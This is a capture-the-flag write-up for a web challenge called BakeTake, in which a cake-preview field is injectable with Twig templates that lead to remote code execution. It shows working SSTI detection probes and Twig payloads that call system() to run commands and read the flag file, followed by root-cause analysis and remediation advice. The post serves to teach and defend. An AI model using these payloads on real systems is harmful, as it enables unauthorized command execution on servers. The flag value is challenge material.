---
title: "HackTheWeb CTF 2026: BakeTake (Web, SSTI)"
description: "A Twig template injection turned into remote code execution."
date: 2026-12-10 16:20:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, ssti, twig, rce]
---

{% raw %}
## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / SSTI (Twig) to RCE |
| **Difficulty** | Easy (100 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{907e5c0d12bddc31d6342c8cf91fb305}` |
| **Solved By** | **0xR3v3ng3r** |

---

![BakeTake: overview](/assets/img/posts/hacktheweb/hacktheweb-baketake-01-brief.svg){: .shadow .rounded-10 }


### Server-Side Template Injection (Twig) to code execution

**Overview.** BakeTake is a cake shop: you design a cake, type a message, and the site shows a "Your cake will say..." preview. Briefing: *"Take a close look at how it builds that preview."* The message is inserted into a **template engine**.

**Reconnaissance.** The design form (`/order.php`) posts to **`/preview.php`** with the fields `cake`, `size`, `flavor`, `occasion`, `message`. The preview returns the message inside a `<p class="cake-msg">Your cake will say: ...</p>`.

**Detecting the SSTI.** I send template expressions:

```bash
t(){ curl -s "$BASE/preview.php" --data-urlencode "cake=round" --data-urlencode "size=S" \
      --data-urlencode "flavor=vanilla" --data-urlencode "occasion=b" \
      --data-urlencode "message=$1" | grep -oE 'cake will say:[^<]*'; }
t '{{7*7}}'       # Your cake will say: 49        <-- evaluation => SSTI
t '{{7*"7"}}'     # Your cake will say: 49        <-- 49 (not 7777777)
```

`{{7*7}}` gives `49`: injection confirmed. The discriminator `{{7*"7"}}` returns **49** (numeric coercion of the string `"7"`), which rules out Jinja2 (that would give `7777777`) and points to **Twig** (PHP).

**Vulnerability analysis.** The server compiles the `message` as a Twig template instead of passing it as a plain variable. Twig exposes filters that can call PHP functions (`map`, `filter`, `sort` with a callback), which leads to command execution.

**Exploitation (RCE).**

```bash
# Proof of execution
t '{{["id"]|filter("system")|join}}'
# Your cake will say: uid=33(www-data) gid=33(www-data) groups=33(www-data)

# Reading the flag
t '{{["cat /flag* /flag.txt 2>&1"]|map("system")|join}}'
# Your cake will say: WEBVERSE{...}
```

**Exploit.** The code above is the full exploit for this challenge (Python standard library only, in the master exploit).

**Flag:** `WEBVERSE{907e5c0d12bddc31d6342c8cf91fb305}`

**The logic behind the flaw.** The fundamental mistake is to **build** a template from user input instead of **rendering** a fixed template to which the input is passed as data. By writing something like `twig.render("Your cake will say: " + userMessage)`, the developer turns user-controlled content into *code* executed by the engine. A server-side template engine is a near-complete interpreter: once you can inject expressions, you can reach command-execution primitives through the exposed filters and objects, so SSTI almost always degenerates into RCE.

**Remediation.** Never concatenate user input into the source of a template. The template "Your cake will say: {{ message }}" must be **fixed**, and `message` passed as a **variable** of the render context (auto-escaping enabled). If user formatting is genuinely required, use a **sandboxed** Twig environment (`SandboxExtension`) with a strict allowlist of tags/filters/functions, and never `system`, `map`, `filter`, and so on. As defense in depth: run the service as an unprivileged user, in a container with no access to the flag file, and validate and length-limit the input.


![BakeTake: exploit run](/assets/img/posts/hacktheweb/hacktheweb-baketake-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **0xR3v3ng3r***
{% endraw %}
